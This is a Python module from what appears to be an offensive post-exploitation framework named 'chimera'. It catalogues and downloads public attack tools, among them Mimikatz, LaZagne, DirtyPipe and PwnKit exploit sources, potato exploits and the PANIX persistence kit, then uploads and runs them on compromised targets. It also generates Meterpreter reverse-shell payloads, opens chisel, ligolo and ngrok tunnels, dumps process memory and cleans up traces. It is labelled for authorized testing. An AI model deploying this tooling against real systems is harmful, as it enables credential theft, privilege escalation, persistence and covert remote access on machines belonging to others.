"""Post-exploitation modules: ship tooling to the target and run it.

Each module is small and data-driven. Downloadable tools live in the
CATALOG; fetch_tool() grabs and caches them under ~/.chimera/tools and
transparently gunzips/untars release assets. Modules then push them to the
session's working directory and, for the noisy ones, run them in the
background on the target so the shell channel stays free.

Everything here is for authorized testing only.
"""
from __future__ import annotations

import gzip
import io
import shutil
import tarfile
import urllib.request
from dataclasses import dataclass, field
from pathlib import Path

from . import config, ui

# GitHub release assets are version-pinned; bump these when they go stale.
_CHISEL_VER = "1.10.1"
_LIGOLO_VER = "0.8.2"

GHOSTPACK = "https://raw.githubusercontent.com/r3motecontrol/Ghostpack-CompiledBinaries/master"
POWERSPLOIT = "https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master"
PEASS = "https://github.com/peass-ng/PEASS-ng/releases/latest/download"


@dataclass
class Tool:
    url: str
    platform: str = "any"      # 'unix' | 'windows' | 'any'
    filename: str = ""          # final name on disk/target (default: from url)
    member: str = ""            # for .tar.gz: substring of the member to keep

    def name_on_disk(self) -> str:
        if self.filename:
            return self.filename
        base = self.url.rstrip("/").split("/")[-1]
        for ext in (".gz", ".tgz", ".tar"):
            if base.endswith(ext):
                base = base[: -len(ext)]
        return base


CATALOG: dict[str, Tool] = {
    # --- unix privesc ---
    "linpeas": Tool(f"{PEASS}/linpeas.sh", "unix", "linpeas.sh"),
    "lse": Tool("https://raw.githubusercontent.com/diego-treitos/"
                "linux-smart-enumeration/master/lse.sh", "unix", "lse.sh"),
    "deepce": Tool("https://raw.githubusercontent.com/stealthcopter/"
                   "deepce/main/deepce.sh", "unix", "deepce.sh"),
    "pspy": Tool("https://github.com/DominicBreuker/pspy/releases/latest/"
                 "download/pspy64", "unix", "pspy64"),
    "les": Tool("https://raw.githubusercontent.com/The-Z-Labs/"
                "linux-exploit-suggester/master/linux-exploit-suggester.sh",
                "unix", "linux-exploit-suggester.sh"),
    "traitor": Tool("https://github.com/liamg/traitor/releases/latest/"
                    "download/traitor-amd64", "unix", "traitor"),
    "dirtypipe": Tool("https://raw.githubusercontent.com/AlexisAhmed/"
                      "CVE-2022-0847-DirtyPipe-Exploits/main/exploit-1.c",
                      "unix", "dirtypipe.c"),
    "pwnkit": Tool("https://raw.githubusercontent.com/ly4k/PwnKit/main/"
                   "PwnKit.c", "unix", "pwnkit.c"),
    "panix": Tool("https://raw.githubusercontent.com/Aegrah/PANIX/main/"
                  "panix.sh", "unix", "panix.sh"),
    # --- windows privesc ---
    "winpeas": Tool(f"{PEASS}/winPEASany.exe", "windows", "winPEASany.exe"),
    "winpeas_bat": Tool(f"{PEASS}/winPEAS.bat", "windows", "winPEAS.bat"),
    "powerup": Tool(f"{POWERSPLOIT}/Privesc/PowerUp.ps1", "windows",
                    "PowerUp.ps1"),
    "privesccheck": Tool("https://raw.githubusercontent.com/itm4n/"
                         "PrivescCheck/master/PrivescCheck.ps1", "windows",
                         "PrivescCheck.ps1"),
    "fullpowers": Tool("https://github.com/itm4n/FullPowers/releases/latest/"
                       "download/FullPowers.exe", "windows", "FullPowers.exe"),
    "enablealltokenprivs": Tool("https://raw.githubusercontent.com/"
                                "fashionproof/EnableAllTokenPrivs/master/"
                                "EnableAllTokenPrivs.ps1", "windows",
                                "EnableAllTokenPrivs.ps1"),
    "godpotato": Tool("https://github.com/BeichenDream/GodPotato/releases/"
                      "latest/download/GodPotato-NET4.exe", "windows",
                      "GodPotato-NET4.exe"),
    "sigmapotato": Tool("https://github.com/tylerdotrar/SigmaPotato/releases/"
                        "latest/download/SigmaPotato.exe", "windows",
                        "SigmaPotato.exe"),
    "printspoofer": Tool("https://github.com/itm4n/PrintSpoofer/releases/"
                         "latest/download/PrintSpoofer64.exe", "windows",
                         "PrintSpoofer64.exe"),
    # --- windows cred dump ---
    "mimikatz": Tool("https://github.com/gentilkiwi/mimikatz/releases/latest/"
                     "download/mimikatz_trunk.zip", "windows",
                     "mimikatz_trunk.zip"),
    "lazagne": Tool("https://github.com/AlessandroZ/LaZagne/releases/latest/"
                    "download/LaZagne.exe", "windows", "LaZagne.exe"),
    "snaffler": Tool("https://github.com/SnaffCon/Snaffler/releases/latest/"
                     "download/Snaffler.exe", "windows", "Snaffler.exe"),
    "sharpweb": Tool(f"{GHOSTPACK}/SharpChrome.exe", "windows",
                     "SharpChrome.exe"),
    # --- active directory ---
    "powerview": Tool(f"{POWERSPLOIT}/Recon/PowerView.ps1", "windows",
                      "PowerView.ps1"),
    "sharphound": Tool("https://github.com/SpecterOps/SharpHound/releases/"
                       "latest/download/SharpHound.zip", "windows",
                       "SharpHound.zip"),
    "rubeus": Tool(f"{GHOSTPACK}/Rubeus.exe", "windows", "Rubeus.exe"),
    "certify": Tool(f"{GHOSTPACK}/Certify.exe", "windows", "Certify.exe"),
    "seatbelt": Tool(f"{GHOSTPACK}/Seatbelt.exe", "windows", "Seatbelt.exe"),
    "adpeas": Tool("https://raw.githubusercontent.com/61106960/adPEAS/main/"
                   "adPEAS.ps1", "windows", "adPEAS.ps1"),
    # --- pivoting ---
    "chisel_linux": Tool(f"https://github.com/jpillora/chisel/releases/"
                         f"download/v{_CHISEL_VER}/chisel_{_CHISEL_VER}_"
                         f"linux_amd64.gz", "unix", "chisel"),
    "chisel_windows": Tool(f"https://github.com/jpillora/chisel/releases/"
                           f"download/v{_CHISEL_VER}/chisel_{_CHISEL_VER}_"
                           f"windows_amd64.gz", "windows", "chisel.exe"),
    "ligolo_linux": Tool(f"https://github.com/nicocha30/ligolo-ng/releases/"
                         f"download/v{_LIGOLO_VER}/ligolo-ng_agent_"
                         f"{_LIGOLO_VER}_linux_amd64.tar.gz", "unix",
                         "ligolo-agent", member="agent"),
    "ligolo_windows": Tool(f"https://github.com/nicocha30/ligolo-ng/releases/"
                           f"download/v{_LIGOLO_VER}/ligolo-ng_agent_"
                           f"{_LIGOLO_VER}_windows_amd64.zip", "windows",
                           "ligolo-agent.exe", member="agent"),
    # --- forensics / persistence ---
    "uac": Tool("https://github.com/tclahr/uac/archive/refs/heads/main.tar.gz",
                "unix", "uac.tar.gz"),
}


# ------------------------------------------------------------------------- #
# fetch + cache                                                             #
# ------------------------------------------------------------------------- #
def fetch_tool(name: str) -> Path | None:
    tool = CATALOG.get(name)
    if not tool:
        ui.err(f"unknown tool: {name}")
        return None
    out = config.TOOLS_DIR / tool.name_on_disk()
    if out.is_file() and out.stat().st_size > 0:
        return out
    try:
        ui.info(f"downloading {name} <- {tool.url}")
        req = urllib.request.Request(tool.url,
                                     headers={"User-Agent": "chimera"})
        with urllib.request.urlopen(req, timeout=90) as r:  # noqa: S310
            blob = r.read()
    except Exception as exc:  # noqa: BLE001
        ui.err(f"download of {name} failed: {exc}")
        return None

    url = tool.url.lower()
    try:
        if url.endswith((".tar.gz", ".tgz")):
            blob = _extract_from_tar(blob, tool.member)
        elif url.endswith(".gz"):
            blob = gzip.decompress(blob)
        # .zip assets (sharphound, mimikatz, ligolo windows) are left as-is;
        # they are uploaded whole and unzipped on the target.
    except Exception as exc:  # noqa: BLE001
        ui.err(f"unpacking {name} failed: {exc}")
        return None
    if blob is None:
        ui.err(f"could not find the wanted member in {name}")
        return None
    out.write_bytes(blob)
    ui.good(f"cached {name} ({len(blob)} bytes) -> {out}")
    return out


def _extract_from_tar(blob: bytes, member_hint: str) -> bytes | None:
    with tarfile.open(fileobj=io.BytesIO(blob), mode="r:gz") as tf:
        members = [m for m in tf.getmembers() if m.isfile()]
        if member_hint:
            cand = [m for m in members if member_hint in m.name]
            members = cand or members
        if not members:
            return None
        # Prefer the largest file (the actual binary over READMEs).
        members.sort(key=lambda m: m.size, reverse=True)
        f = tf.extractfile(members[0])
        return f.read() if f else None


# ------------------------------------------------------------------------- #
# module framework                                                          #
# ------------------------------------------------------------------------- #
@dataclass
class Module:
    category: str
    name: str
    help: str
    platform: str                       # 'unix' | 'windows' | 'any'
    run: "callable"
    args: str = ""                       # usage hint shown in help

    def applies(self, sess) -> bool:
        return self.platform == "any" or self.platform == sess.os_type


def _upload_set(sess, names: list[str]) -> int:
    ok = 0
    for n in names:
        p = fetch_tool(n)
        if p and sess.upload(str(p)):
            ok += 1
    ui.good(f"uploaded {ok}/{len(names)} tools to {sess.cwd or '(workdir)'}")
    return ok


def _upload_and_run_bg(sess, name: str, run_tpl: str, label: str) -> None:
    p = fetch_tool(name)
    if not p or not sess.upload(str(p)):
        return
    remote = sess.resolve_remote(CATALOG[name].name_on_disk())
    sess.run_background(run_tpl.format(path=remote), label)


# -- module implementations --------------------------------------------- #
def _m_privesc_scripts(sess, console, args):
    names = (["linpeas", "lse", "deepce", "pspy"] if sess.os_type == "unix"
             else ["winpeas", "powerup", "privesccheck", "fullpowers",
                   "enablealltokenprivs"])
    _upload_set(sess, names)


def _m_peass(sess, console, args):
    if sess.os_type == "unix":
        _upload_and_run_bg(sess, "linpeas", "sh {path}", "linpeas")
    else:
        _upload_and_run_bg(sess, "winpeas", "{path}", "winpeas")


def _m_lse(sess, console, args):
    _upload_and_run_bg(sess, "lse", "sh {path} -l1", "lse")


def _m_les(sess, console, args):
    _upload_and_run_bg(sess, "les", "sh {path}", "les")


def _m_traitor(sess, console, args):
    p = fetch_tool("traitor")
    if p and sess.upload(str(p)):
        ui.info("run it on the target:  "
                f"{sess.resolve_remote('traitor')} -a")


def _m_local_exploits(sess, console, args):
    _upload_set(sess, ["dirtypipe", "pwnkit"])
    ui.info("compile on target, e.g.: gcc dirtypipe.c -o dp && ./dp")


def _m_potato(sess, console, args):
    _upload_set(sess, ["godpotato", "sigmapotato", "printspoofer"])


def _m_credump(sess, console, args):
    _upload_set(sess, ["mimikatz", "lazagne", "snaffler", "sharpweb"])


def _m_ad(sess, console, args):
    _upload_set(sess, ["powerview", "sharphound", "rubeus", "certify",
                       "seatbelt", "adpeas"])


def _m_ligolo(sess, console, args):
    name = "ligolo_linux" if sess.os_type == "unix" else "ligolo_windows"
    p = fetch_tool(name)
    if p and sess.upload(str(p)):
        ui.info("on your box run the ligolo proxy; then on target:  "
                f"{sess.resolve_remote(CATALOG[name].name_on_disk())} "
                "-connect <you>:11601 -ignore-cert")


def _m_chisel(sess, console, args):
    name = "chisel_linux" if sess.os_type == "unix" else "chisel_windows"
    p = fetch_tool(name)
    if p and sess.upload(str(p)):
        ui.info("start a chisel server on your box:  chisel server -p 8000 "
                "--reverse ; then on target: chisel client <you>:8000 R:socks")


def _m_ngrok(sess, console, args):
    port = args[0] if args else "4444"
    if not shutil.which("ngrok"):
        ui.err("ngrok is not installed on your box")
        return
    import subprocess
    ui.info(f"starting: ngrok tcp {port}  (Ctrl-C in its window to stop)")
    subprocess.Popen(["ngrok", "tcp", str(port)])


def _m_uac(sess, console, args):
    p = fetch_tool("uac")
    if not p or not sess.upload(str(p)):
        return
    wd = sess.remote_workdir()
    tar = sess.resolve_remote("uac.tar.gz")
    sess.run_background(
        f"cd {wd} && tar xzf {tar} && cd uac-main && "
        f"./uac -p full {wd}/uac-out", "uac")


def _m_procmemdump(sess, console, args):
    if not args:
        ui.err("usage: run linux_procmemdump <pid>")
        return
    pid = args[0]
    script = (
        f"pid={pid}; grep rw-p /proc/$pid/maps 2>/dev/null | while read line; do "
        "a=$(echo $line|cut -d- -f1); b=$(echo $line|cut -d- -f2|cut -d' ' -f1); "
        'da=$((16#$a)); db=$((16#$b)); '
        "dd if=/proc/$pid/mem bs=1 skip=$da count=$((db-da)) 2>/dev/null; done")
    sess.run_background(script, f"procmem_{pid}")


def _m_panix(sess, console, args):
    p = fetch_tool("panix")
    if p and sess.upload(str(p)):
        ui.info(f"run on target (root):  sh {sess.resolve_remote('panix.sh')} --help")


def _m_meterpreter(sess, console, args):
    import subprocess
    if not shutil.which("msfvenom"):
        ui.err("msfvenom not found on your box")
        return
    lhost = console.lhost
    lport = args[0] if args else "5555"
    if sess.os_type == "windows":
        payload, ext, fmt = "windows/x64/meterpreter/reverse_tcp", "exe", "exe"
    else:
        payload, ext, fmt = "linux/x64/meterpreter/reverse_tcp", "elf", "elf"
    out = config.TOOLS_DIR / f"met_{lport}.{ext}"
    ui.info(f"generating {payload} -> {out}")
    subprocess.run(["msfvenom", "-p", payload, f"LHOST={lhost}",
                    f"LPORT={lport}", "-f", fmt, "-o", str(out)], check=False)
    if out.is_file() and sess.upload(str(out)):
        ui.info(f"start a handler:  msfconsole -q -x 'use exploit/multi/handler;"
                f" set payload {payload}; set LHOST {lhost}; set LPORT {lport};"
                f" run'  then execute {sess.resolve_remote(out.name)} on target")


def _m_cleanup(sess, console, args):
    sess.cleanup()


REGISTRY: list[Module] = [
    # -- enumerate / escalate --
    Module("Local Enumeration", "enum_kit",
           "Stage the enum scripts for this OS: linpeas/lse/deepce/pspy on "
           "Unix, winpeas/powerup/privesccheck/fullpowers/"
           "enablealltokenprivs on Windows", "any", _m_privesc_scripts),
    Module("Local Enumeration", "peass",
           "Fire PEASS-ng detached and pull the report back when it ends",
           "any", _m_peass),
    Module("Local Enumeration", "smart_enum",
           "Fire linux-smart-enumeration detached", "unix", _m_lse),
    Module("Local Enumeration", "suggester",
           "Fire linux-exploit-suggester detached", "unix", _m_les),
    # -- exploit --
    Module("Escalation", "kernel_exploits",
           "Stage DirtyPipe and PwnKit sources to build on target", "unix",
           _m_local_exploits),
    Module("Escalation", "potatoes",
           "Stage the potato family (GodPotato, SigmaPotato, PrintSpoofer)",
           "windows", _m_potato),
    Module("Escalation", "autopwn",
           "Stage Traitor for one-shot local privesc attempts", "unix",
           _m_traitor),
    # -- loot --
    Module("Loot", "cred_kit",
           "Stage credential tooling (Mimikatz, LaZagne, Snaffler, SharpWeb)",
           "windows", _m_credump),
    # -- domain --
    Module("Domain", "ad_kit",
           "Stage AD tooling (PowerView, SharpHound, GhostPack "
           "Rubeus/Certify/Seatbelt, adPEAS)", "windows", _m_ad),
    # -- tunnel out --
    Module("Tunneling", "ligolo", "Stage the Ligolo-ng agent", "any",
           _m_ligolo),
    Module("Tunneling", "chisel", "Stage the Chisel client", "any",
           _m_chisel),
    Module("Tunneling", "quicktunnel", "Open a TCP tunnel with ngrok", "any",
           _m_ngrok, args="<port>"),
    # -- stay --
    Module("Foothold", "implant", "Stage PANIX persistence toolkit", "unix",
           _m_panix),
    # -- collect --
    Module("Collection", "artifacts",
           "Collect host artifacts with UAC detached", "unix", _m_uac),
    Module("Collection", "memgrab",
           "Dump a process's memory detached (root needed)", "unix",
           _m_procmemdump, args="<pid>"),
    # -- extras --
    Module("Extras", "msf_stage",
           "Build a Meterpreter payload with msfvenom and stage it", "any",
           _m_meterpreter, args="[lport]"),
    Module("Extras", "sweep",
           "Wipe every file Chimera dropped on this target", "any",
           _m_cleanup),
]

BY_NAME: dict[str, Module] = {m.name: m for m in REGISTRY}


def print_modules(sess=None) -> None:
    from .ui import C, plain
    plain(f"\n{C.BOLD}modules{C.RESET}  "
          f"{C.DIM}(run with: run <name> [args]){C.RESET}")
    plain(f"{C.GREY}{'-' * 72}{C.RESET}")
    cat = None
    for m in REGISTRY:
        if m.category != cat:
            cat = m.category
            plain(f"{C.YELLOW}{cat}{C.RESET}")
        gate = "" if (sess is None or m.applies(sess)) else \
            f"  {C.DIM}({m.platform}-only){C.RESET}"
        usage = f" {C.DIM}{m.args}{C.RESET}" if m.args else ""
        plain(f"  {C.CYAN}{m.name:<24}{C.RESET}{usage}")
        plain(f"      {C.DIM}{m.help}{C.RESET}{gate}")
    plain(f"{C.GREY}{'-' * 72}{C.RESET}\n")
